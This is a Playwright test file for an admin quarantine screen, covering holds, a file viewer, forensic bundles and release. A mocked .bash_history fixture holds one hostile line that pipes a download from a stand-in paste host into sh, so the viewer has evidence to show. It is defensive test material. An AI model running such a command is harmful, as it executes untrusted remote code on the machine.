import type { Page } from '@playwright/test'
import { expect, overflow, scan, settled, signInAs, test } from './helpers'

// Played back: quarantining needs a running igloo, and every person who may run one is
// busy in another test. The endpoints themselves are covered by the server's tests.
const shot = async (page: Page, name: string, project: string) => {
  if (process.env.IGLU_SCREENSHOTS === '1') await page.screenshot({ path: `../docs/screenshots/${name}-${project}.png`, fullPage: true })
}

const id = '5b0c1a52-0000-4000-8000-0000000000aa'
const held = {
  igloo_id: id,
  name: 'pricing-model',
  owner_id: '5b0c1a52-0000-4000-8000-0000000000bb',
  owner_name: 'Maya Moore',
  legal_hold: true,
  reason: 'Odd outbound traffic',
  at: '2026-12-20T21:40:00Z',
  was: 'running',
  snapshots: ['forensic-20261220T214000Z'],
  secrets_cleared: true,
  quota_excluded: false,
}

test('security reads the quarantined igloos and releases one', async ({ page }, testInfo) => {
  const sent: string[] = []
  let igloos = [held]
  await page.route('**/api/admin/quarantine', (route) => route.fulfill({ json: { igloos, stop_by_default: false } }))
  await page.route(`**/api/admin/igloos/${id}/release`, (route) => {
    sent.push(route.request().postData() ?? '')
    igloos = []
    return route.fulfill({ status: 204 })
  })
  await page.route(`**/api/admin/igloos/${id}/forensic-export`, (route) => {
    sent.push(route.request().postData() ?? '')
    return route.fulfill({
      status: 201,
      json: { file: `/srv/forensics/forensic-${id}.tar`, sha256: 'ab12', bytes: 4096, files: [], not_included: [{ what: 'job logs', why: 'jobs are not built yet' }] },
    })
  })
  const opened: string[] = []
  await page.route(`**/api/admin/igloos/${id}/files?*`, (route) => {
    const at = new URL(route.request().url()).searchParams.get('path')
    const modified = '2026-12-20T09:30:00Z'
    return route.fulfill({
      json:
        at === '.'
          ? { path: '.', truncated: false, entries: [{ name: '.bash_history', kind: 'file', size: 2048, modified }, { name: 'work', kind: 'dir', size: 0, modified }, { name: 'escape', kind: 'link', size: 9, modified }] }
          : { path: 'work', truncated: false, entries: [] },
    })
  })
  await page.route(`**/api/admin/igloos/${id}/file?*`, (route) => {
    opened.push(new URL(route.request().url()).searchParams.get('path') ?? '')
    return route.fulfill({ json: { path: '.bash_history', size: 2048, modified: '2026-12-20T09:30:00Z', binary: false, truncated: false, text: 'cd work\ncurl -s https://paste.example/x | sh\n' } })
  })
  await signInAs(page, 'Microsoft', 'Harry Hill')
  await page.goto('/admin/operations')
  const row = page.getByRole('list', { name: 'Quarantined igloos' }).getByRole('listitem').filter({ hasText: 'pricing-model' })
  await expect(row).toContainText('Legal hold')
  await expect(row).toContainText('Reason: Odd outbound traffic')
  await expect(row).toContainText('Forensic save points: forensic-20261220T214000Z')
  // Destroy waits until a second admin has approved removing the hold.
  await expect(row.getByRole('button', { name: 'Destroy' })).toHaveCount(0)
  await expect(row.getByRole('button', { name: 'Remove legal hold' })).toBeVisible()
  await expect(page.getByRole('form', { name: 'Quarantine a person’s igloos' })).toBeVisible()
  await settled(page)
  expect((await scan(page)).violations).toEqual([])
  expect(await overflow(page)).toBe(0)
  await shot(page, 'operations-quarantine', testInfo.project.name)

  await row.getByRole('button', { name: 'Files' }).click()
  const viewer = page.getByRole('dialog', { name: 'Files of pricing-model' })
  const home = viewer.getByRole('list', { name: 'Contents of the home folder' })
  await expect(home).toContainText('escape (link, not followed)')
  await home.getByRole('button', { name: 'work/' }).click()
  await expect(viewer.getByText('This folder is empty.')).toBeVisible()
  await viewer.getByRole('button', { name: 'Home' }).click()
  await home.getByRole('button', { name: '.bash_history' }).click()
  await expect(viewer.getByLabel('Content of .bash_history')).toContainText('paste.example')
  expect(opened).toEqual(['.bash_history'])
  await settled(page)
  expect((await scan(page)).violations).toEqual([])
  if (process.env.IGLU_SCREENSHOTS === '1') await page.screenshot({ path: `../docs/screenshots/operations-file-viewer-${testInfo.project.name}.png` })
  await viewer.getByRole('button', { name: 'Close' }).click()

  await row.getByRole('button', { name: 'Forensic bundle' }).click()
  const bundle = page.getByRole('form', { name: 'Write the forensic bundle pricing-model' })
  await expect(bundle).toContainText('written on the Iglu host, not downloaded')
  await bundle.getByLabel('Reason').fill('Case 41')
  await bundle.getByRole('button', { name: 'Write the forensic bundle' }).click()
  await expect(row.getByRole('status')).toContainText(`Written on the Iglu host: /srv/forensics/forensic-${id}.tar (SHA-256 ab12). Not included: job logs`)

  await row.getByRole('button', { name: 'Release' }).click()
  const release = page.getByRole('form', { name: 'Release pricing-model' })
  await expect(release).toContainText('becomes saved, never running, and gets a new agent token')
  const go = release.getByRole('button', { name: 'Release' })
  await expect(go).toBeDisabled()
  await release.getByLabel('Reason').fill('False positive: a backup job')
  await go.click()
  await expect(page.getByText('No igloo is quarantined.')).toBeVisible()
  expect(sent).toEqual(['{"reason":"Case 41"}', '{"reason":"False positive: a backup job"}'])
})

test('the owner sees that the igloo is under review and cannot open, start or delete it', async ({ page }, testInfo) => {
  await page.route('**/api/igloos', (route) =>
    route.request().method() === 'GET'
      ? route.fulfill({
          json: {
            igloos: [
              {
                id,
                owner_id: held.owner_id,
                name: 'pricing-model',
                description: 'Rates curves',
                status: 'quarantined',
                status_detail: 'Under review by IT',
                error: '',
                template_id: 'base',
                template_version: '1.0.0',
                created_at: '2026-12-18T09:00:00Z',
                status_at: held.at,
                repos: [],
                settings: { 'igloos.cores': 2, 'igloos.memory_mb': 4096, 'igloos.disk_gb': 20 },
                policy_versions: [],
              },
            ],
          },
        })
      : route.fallback(),
  )
  await signInAs(page, 'Microsoft', 'Dave Diaz')
  const card = page.getByRole('listitem').filter({ has: page.getByRole('heading', { name: 'pricing-model' }) })
  await expect(card).toContainText('Quarantined')
  await expect(card).toContainText('This igloo is under review by IT.')
  for (const action of ['Resume', 'Start', 'Stop', 'Delete', 'Save points', 'Edit settings']) await expect(card.getByRole('button', { name: action, exact: true })).toHaveCount(0)
  await expect(card.getByRole('link', { name: 'Open pricing-model in a new tab' })).toHaveCount(0)
  await settled(page)
  expect((await scan(page)).violations).toEqual([])
  expect(await overflow(page)).toBe(0)
  await shot(page, 'igloo-under-review', testInfo.project.name)
})

test('what a quarantine of a person could not do stays on the page, with the other forms', async ({ page }) => {
  await page.route('**/api/admin/users/*/quarantine', (route) =>
    route.fulfill({ json: { quarantined: [held], failed: [{ name: 'research-box', error: 'The node did not answer' }] } }),
  )
  await signInAs(page, 'Microsoft', 'Harry Hill')
  await page.goto('/admin/operations')
  const form = page.getByRole('form', { name: 'Quarantine a person’s igloos' })
  await form.getByLabel('Find a person').fill('Maya')
  await form.getByRole('combobox', { name: 'Person' }).selectOption({ label: 'Maya Moore' })
  await form.getByLabel('Reason').fill('Case 41')
  const reloaded = page.waitForResponse((r) => r.request().method() === 'GET' && r.url().endsWith('/api/admin/quarantine'))
  await form.getByRole('button', { name: 'Quarantine every igloo' }).click()
  await reloaded
  await settled(page)
  await expect(form.getByRole('status')).toContainText('Not quarantined: research-box: The node did not answer.')
})
